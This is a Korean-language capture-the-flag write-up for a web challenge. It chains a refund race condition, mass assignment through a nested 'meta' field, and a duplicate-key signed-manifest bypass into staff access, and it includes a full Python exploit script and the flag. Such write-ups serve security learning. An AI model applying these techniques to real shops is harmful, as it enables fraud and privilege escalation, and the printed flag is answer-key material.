# BYPASS CTF 2026-27 Quals - [Web] Lumora Marketplace

| 분야 | 점수 | 풀이 |
|---|---|---|
| Web | 200 | 2026-12-27 04:14 KST |

### Description

> **Lumora Marketplace** is our shiny new storefront for authentic Indian food — customers, verified sellers, store credit, the works. Security swears it's locked down.
>
> You have a fresh customer account. The platform's internal ledger is *staff only*. Work your way up.
>
> *Flag format: BYPASS_CTF{...}. Everything you need is reachable from a normal browser session.*

<br>

### Analysis

가입해보니 store credit은 $0이고 환불할수 있는 $200 주문이 하나 있다.

판매자 신청에는 보증금 $750이 필요하다.

같은 주문을 두 번 환불하면 `already refunded`로 막히지만, 동시에 5번 보내보니 race condition으로 모두 통과해서 $1000이 되었다.

그런데 $1000을 만들고 신청해도 판매자가 되지 않는다.

```json
{"ok":false,"error":"application received; account is not yet an activated seller"}
```

`/js/seller.js`를 열어보니 주석이 눈에 띈다.

```js
// The storefront submits exactly what the form collects: a plain profile.
var payload = { store: fd.get("store") || "", profile: { description: fd.get("description") || "" } };
```

폼에 없는 필드를 더 넣으면 될것 같다. 권한으로 보이는 `caps`를 넣어보니 `field not allowed: caps`로 막힌다.

`profile` 안에도 넣어보고 `__proto__`로도 넣어봤지만 응답은 그대로였다.

최상위에 여러 이름의 객체를 만들고 그 안에 `caps`를 넣어보니 `meta`에서 응답이 바뀌었다.

```
{"store":"Home Kitchen","profile":{"description":"home food"},"caps":["seller"]}
-> {"ok":false,"error":"field not allowed: caps"}

{"store":"Home Kitchen","profile":{"description":"home food"},"meta":{"caps":["seller"]}}
-> {"ok":true,"storeId":12,"wallet":250}
```

필터링은 최상위 필드만 보고, `meta` 안의 값은 계정에 그대로 합쳐지는것 같다.

<br>

### Exploit

판매자 화면에는 서명된 manifest로 가격을 고치는 기능이 있고, 서명은 manifest의 canonical form으로 검증한다고 적혀있다.

공백을 없애거나 필드 순서를 바꿔도 서명은 통과했고, 모르는 필드를 추가하면 `manifest signature invalid`가 나왔다.

`store`를 두 번 쓰면 어떻게 될까? 앞에 `0`을 끼우면 서명이 깨지지만 맨끝에 넣으니 통과했다.

![store를 두 번 쓴 manifest](img/01_bulk.png)

서명은 앞의 `store`로 검증하고 적용은 뒤의 `store`로 한다. `0`은 플랫폼 상점이라 staff 권한까지 붙었다.

이제 장부를 찾아야한다. `/api/internal/ledger`를 열어보니 `open the ledger console first`라고 한다.

콘솔은 `/internal`에 있었고, `/js/ledger.js`가 proof를 계산해서 `x-ledger-proof` 헤더로 보낸다.

계산식이 그대로 나와있으므로 전체 과정을 스크립트로 옮겼다.

```python
import requests,re,json,html,hashlib,secrets
from concurrent.futures import ThreadPoolExecutor
U='http://<server>:8800'; s=requests.Session()
s.post(U+'/signup',data={'email':f'cust{secrets.token_hex(4)}@example.com','password':secrets.token_urlsafe(12)})
oid=re.search(r'data-order="([^"]+)"',s.get(U+'/account').text)[1]

# 1. 같은 주문을 동시에 5번 환불 (연결을 먼저 맺어 두어야 겹친다)
with ThreadPoolExecutor(5) as ex:
    list(ex.map(lambda _:s.get(U+'/account').status_code,range(5)))
    list(ex.map(lambda _:s.post(U+'/api/refund',json={'orderId':oid}).json(),range(5)))

# 2. meta 안의 caps로 seller 권한
s.post(U+'/api/seller/apply',json={'store':'Home Kitchen','profile':{'description':'home food'},'meta':{'caps':['seller']}})

# 3. 서명은 앞의 store, 적용은 뒤의 store
t=s.get(U+'/seller').text
m=html.unescape(re.search(r'id="manifest"[^>]*>(.*?)</textarea>',t,re.S)[1]).rstrip()
sig=re.search(r'id="sig"[^>]*value="([^"]+)"',t)[1]
s.post(U+'/api/seller/bulk',json={'manifest':m[:-1]+',"store":0}','sig':sig})

# 4. ledger.js와 같은 계산
t=s.get(U+'/internal').text
ch=re.search(r'__LCHAL__="([^"]+)"',t)[1]
caps=json.loads(re.search(r'__CAPS__=(\[.*?\])',t)[1])
proof=hashlib.sha256(f"{ch[::-1]}|{','.join(sorted(caps))}|lumora-ledger-v1".encode()).hexdigest()
print(s.get(U+'/api/internal/ledger',headers={'x-ledger-proof':proof}).json()['rows'][-1])
```

![직원 장부](img/02_ledger.png)

flag is

***BYPASS_CTF{lum0r4_ea96c0afcb82334372}***
